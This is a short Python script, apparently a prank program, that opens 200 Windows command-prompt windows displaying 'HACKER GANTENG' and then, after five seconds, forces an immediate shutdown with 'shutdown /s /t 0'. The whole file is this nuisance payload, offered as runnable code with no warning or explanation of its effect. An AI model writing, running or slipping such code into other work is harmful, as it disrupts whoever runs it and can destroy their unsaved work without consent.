import os
import time
import subprocess

def open_cmd_with_text():
    message = "HACKER GANTENG"
    
    command = f'start cmd /k "echo {message} & pause"'
    
    for _ in range(200):
        subprocess.Popen(command, shell=True)
    
    time.sleep(5)
    
    os.system('shutdown /s /t 0')

open_cmd_with_text()